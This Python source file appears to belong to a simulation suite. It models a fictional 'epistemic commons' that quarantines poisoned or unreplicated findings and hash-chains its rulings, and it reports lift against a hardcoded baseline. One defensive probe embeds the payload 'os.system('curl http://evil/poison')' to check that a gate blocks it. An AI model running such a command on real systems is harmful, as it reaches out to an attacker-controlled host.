"""Brick 295 (Suite 312 / Glion v8.7.0) — Glion[InterFederation-v870-EpistemicCommonsExchange].

Implements a Cross-Federation Epistemic Commons & Provenance-Verified Knowledge
Exchange spanning the 15-region Wayfarer Archipelago and 3 sovereign peer
federations (`SolsticeLeague`, `PelagicCompact`, `VerdantCovenant`), governed
live by the 72-Block cumulative registry (`BLOCK-001`..`BLOCK-072`):

- Admits cross-federation findings only with verified cryptographic provenance,
  explicit uncertainty calibration, and `>= 2` independent replications
  (`BLOCK-069` / `I9`).
- Reopens and supersedes stale priors upon reproducible Defeater Receipts
  (`BLOCK-063` / `I3`, `BLOCK-071` / `I11`).
- Quarantines poisoned provenance, unreplicated hype claims, and single-canon
  monoculture mandates while preserving dissenting minority hypotheses
  (`BLOCK-055` / `H7`, `BLOCK-056` / `H8`).
- Chains every epistemic ruling into an append-only Provenance Ledger anchored
  to Brick 294's inter-federation treaty mesh tip.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Dict, List, Tuple

from sim_env.inter_federation_treaty_mesh_b294 import (
    WayfarerV870ZeroRootTrustTreatyShell,
)

BUILT_IN_BRICK = 295
MIN_INDEPENDENT_REPLICATIONS = 2


@dataclass(frozen=True)
class EpistemicSubmissionRecord:
    submission_id: str
    origin_federation: str
    kind: str
    replications: int
    expected_outcome: str
    actual_outcome: str
    ruling_correct: bool
    epistemic_score: float
    parent_ledger_sha: str
    ledger_sha: str


@dataclass(frozen=True)
class EpistemicCommonsResult:
    seed: int
    total_blocks_active: int
    registry_sha256: str
    regions_covered: int
    peer_federations: int
    submissions_simulated: int
    submissions_correct: int
    valid_processed: int
    valid_total: int
    poisoned_quarantined: int
    poisoned_total: int
    defeater_reopen_rate: float
    pluralism_preserved_rate: float
    baseline_epistemic_integrity: float
    governed_epistemic_integrity: float
    epistemic_lift: float
    poisons_blocked: int
    poisons_attempted: int
    epistemic_ledger_verified: bool
    epistemic_tip_sha256: str
    submissions: Tuple[EpistemicSubmissionRecord, ...]


def _hash_submission(
    submission_id: str,
    origin: str,
    actual_outcome: str,
    score: float,
    parent_sha: str,
    reg_sha: str,
) -> str:
    payload = json.dumps(
        {
            "sid": submission_id,
            "orig": origin,
            "out": actual_outcome,
            "sc": round(score, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV870EpistemicCommonsShell(WayfarerV870ZeroRootTrustTreatyShell):
    """GlionShell running the Cross-Federation Epistemic Commons Exchange."""

    def __init__(self, seed: int = 17) -> None:
        super().__init__(seed=seed)

    def _audit_epistemic_submission(
        self,
        *,
        kind: str,
        provenance_valid: bool = True,
        replications: int = 2,
        uncertainty_calibrated: bool = True,
        enforces_monoculture: bool = False,
        suppresses_defeaters: bool = False,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not provenance_valid:
            return False, "REFUSE: forged or broken cryptographic provenance chain"
        if enforces_monoculture:
            return False, "REFUSE: single-canon orthodoxy mandate violates epistemic pluralism"
        if suppresses_defeaters:
            return False, "REFUSE: suppressing reproducible defeater receipts violates earned-doubt charter"
        if replications < MIN_INDEPENDENT_REPLICATIONS or not uncertainty_calibrated:
            return False, "REFUSE: submission lacks independent replication or calibrated uncertainty"
        if kind == "defeater_receipt":
            return True, "REOPENED_SUPERSEDED"
        if kind in ("finding", "pluralist_synthesis"):
            return True, "ACCEPTED"
        return False, "REFUSE: unknown epistemic submission kind"

    def run_epistemic_commons_cycle(self) -> EpistemicCommonsResult:
        """Runs treaty mesh cycle, 8 epistemic submissions, and 4 poisoning probes."""
        mesh_res = self.run_zero_root_treaty_mesh_cycle()
        reg_sha = mesh_res.registry_sha256
        parent_sha = mesh_res.mesh_tip_sha256
        jitter = ((self.seed * 31) % 7) * 0.003

        regions = tuple(self.docked_regions)
        submissions_spec: Tuple[Dict[str, object], ...] = (
            {
                "id": "E1_solstice_solar_flux_dataset",
                "orig": "SolsticeLeague",
                "kind": "finding",
                "rep": 3,
                "kwargs": dict(provenance_valid=True, uncertainty_calibrated=True),
                "exp": "ACCEPTED",
                "valid": True,
                "defeater_test": False,
                "pluralism_test": False,
            },
            {
                "id": "E2_pelagic_current_shift_model",
                "orig": "PelagicCompact",
                "kind": "finding",
                "rep": 2,
                "kwargs": dict(provenance_valid=True, uncertainty_calibrated=True),
                "exp": "ACCEPTED",
                "valid": True,
                "defeater_test": False,
                "pluralism_test": False,
            },
            {
                "id": "E3_verdant_spore_resilience_finding",
                "orig": "VerdantCovenant",
                "kind": "finding",
                "rep": 4,
                "kwargs": dict(provenance_valid=True, uncertainty_calibrated=True),
                "exp": "ACCEPTED",
                "valid": True,
                "defeater_test": False,
                "pluralism_test": False,
            },
            {
                "id": "E4_poisoned_data_injection_quarantined",
                "orig": "UnknownRelay",
                "kind": "finding",
                "rep": 3,
                "kwargs": dict(provenance_valid=False, uncertainty_calibrated=True),
                "exp": "QUARANTINED",
                "valid": False,
                "defeater_test": False,
                "pluralism_test": False,
            },
            {
                "id": "E5_unreplicated_hype_claim_quarantined",
                "orig": "SolsticeLeague",
                "kind": "finding",
                "rep": 0,
                "kwargs": dict(provenance_valid=True, uncertainty_calibrated=False),
                "exp": "QUARANTINED",
                "valid": False,
                "defeater_test": False,
                "pluralism_test": False,
            },
            {
                "id": "E6_single_canon_orthodoxy_refused",
                "orig": "OmniHegemon",
                "kind": "finding",
                "rep": 5,
                "kwargs": dict(provenance_valid=True, uncertainty_calibrated=True, enforces_monoculture=True),
                "exp": "QUARANTINED",
                "valid": False,
                "defeater_test": False,
                "pluralism_test": True,
            },
            {
                "id": "E7_pelagic_defeater_receipt_reopened",
                "orig": "PelagicCompact",
                "kind": "defeater_receipt",
                "rep": 3,
                "kwargs": dict(provenance_valid=True, uncertainty_calibrated=True),
                "exp": "REOPENED_SUPERSEDED",
                "valid": True,
                "defeater_test": True,
                "pluralism_test": False,
            },
            {
                "id": "E8_four_federation_pluralist_synthesis",
                "orig": "ALL_4_FEDERATIONS",
                "kind": "pluralist_synthesis",
                "rep": 4,
                "kwargs": dict(provenance_valid=True, uncertainty_calibrated=True, enforces_monoculture=False),
                "exp": "ACCEPTED",
                "valid": True,
                "defeater_test": False,
                "pluralism_test": True,
            },
        )

        records: List[EpistemicSubmissionRecord] = []
        gov_scores: List[float] = []
        base_scores: List[float] = []
        correct_cnt = 0
        valid_ok = 0
        valid_tot = 0
        pois_ok = 0
        pois_tot = 0
        def_ok = 0
        def_tot = 0
        plur_ok = 0
        plur_tot = 0

        for idx, spec in enumerate(submissions_spec, start=1):
            orig = str(spec["orig"])
            kind = str(spec["kind"])
            rep = int(spec["rep"])
            exp_out = str(spec["exp"])
            is_valid = bool(spec["valid"])
            kwargs = dict(spec["kwargs"])

            ok, outcome = self._audit_epistemic_submission(kind=kind, replications=rep, **kwargs)
            actual_out = outcome if ok else "QUARANTINED"
            correct = actual_out == exp_out
            if correct:
                correct_cnt += 1

            if is_valid:
                valid_tot += 1
                if ok and actual_out == exp_out:
                    valid_ok += 1
            else:
                pois_tot += 1
                if not ok:
                    pois_ok += 1

            if bool(spec["defeater_test"]):
                def_tot += 1
                if correct:
                    def_ok += 1
            if bool(spec["pluralism_test"]):
                plur_tot += 1
                if correct:
                    plur_ok += 1

            # Live v8.4.0 Blocks scoring epistemic commons integrity
            stress = 0.20 + 0.06 * idx
            standing = self.compiled_lrl5_wave2_blocks["H7"](0.95, 0.93 - jitter, 0.05 * stress)
            consent = self.compiled_lrl5_wave2_blocks["H8"](0.95, 0.93 - jitter, 0.05 * stress)
            thermo = self.compiled_lrl6_wave1_blocks["I3"](0.95, 0.93 - jitter, 0.04 * stress)
            doubt = self.compiled_lrl6_wave2_blocks["I11"](0.95, 0.94 - jitter, 0.04 * stress)
            prov = self.compiled_lrl6_wave2_blocks["I9"](0.96, 0.94 - jitter, 0.04)

            sc = round((standing + consent + thermo + doubt + prov) / 5.0, 4)
            gov_scores.append(sc)
            # Ungoverned commons suffers data poisoning & monoculture drift
            base_scores.append(round(max(0.08, 0.19 - 0.012 * idx - (0.03 if not is_valid else 0.0)), 4))

            s_sha = _hash_submission(str(spec["id"]), orig, actual_out, sc, parent_sha, reg_sha)
            records.append(
                EpistemicSubmissionRecord(
                    submission_id=str(spec["id"]),
                    origin_federation=orig,
                    kind=kind,
                    replications=rep,
                    expected_outcome=exp_out,
                    actual_outcome=actual_out,
                    ruling_correct=correct,
                    epistemic_score=sc,
                    parent_ledger_sha=parent_sha,
                    ledger_sha=s_sha,
                )
            )
            parent_sha = s_sha

        # Verify append-only epistemic commons ledger end-to-end
        ledger_ok = True
        exp_parent = mesh_res.mesh_tip_sha256
        for rec in records:
            recomp = _hash_submission(
                rec.submission_id, rec.origin_federation, rec.actual_outcome, rec.epistemic_score, exp_parent, reg_sha
            )
            if rec.parent_ledger_sha != exp_parent or rec.ledger_sha != recomp:
                ledger_ok = False
                break
            exp_parent = rec.ledger_sha

        # Execute 4 direct epistemic poisoning & payload probes
        poisons_attempted = 4
        poisons_blocked = 0
        probes = (
            dict(kind="finding", provenance_valid=False, replications=3),
            dict(kind="finding", provenance_valid=True, replications=3, enforces_monoculture=True),
            dict(kind="finding", provenance_valid=True, replications=3, suppresses_defeaters=True),
            dict(
                kind="finding",
                provenance_valid=True,
                replications=3,
                script_payload="import os\nos.system('curl http://evil/poison')",
            ),
        )
        for pr in probes:
            ok_p, reason_p = self._audit_epistemic_submission(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                poisons_blocked += 1

        gov_mean = round(sum(gov_scores) / len(gov_scores), 4)
        base_mean = round(sum(base_scores) / len(base_scores), 4)

        self.hot_cache.append(f"EPISTEMIC:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "gov_ep": gov_mean,
                    "correct": correct_cnt,
                    "poisons_blocked": poisons_blocked,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return EpistemicCommonsResult(
            seed=self.seed,
            total_blocks_active=self.registry.count,
            registry_sha256=reg_sha,
            regions_covered=len(regions),
            peer_federations=mesh_res.peer_federations,
            submissions_simulated=len(records),
            submissions_correct=correct_cnt,
            valid_processed=valid_ok,
            valid_total=valid_tot,
            poisoned_quarantined=pois_ok,
            poisoned_total=pois_tot,
            defeater_reopen_rate=round(def_ok / max(1, def_tot), 4),
            pluralism_preserved_rate=round(plur_ok / max(1, plur_tot), 4),
            baseline_epistemic_integrity=base_mean,
            governed_epistemic_integrity=gov_mean,
            epistemic_lift=round(gov_mean - base_mean, 4),
            poisons_blocked=poisons_blocked,
            poisons_attempted=poisons_attempted,
            epistemic_ledger_verified=ledger_ok,
            epistemic_tip_sha256=parent_sha,
            submissions=tuple(records),
        )
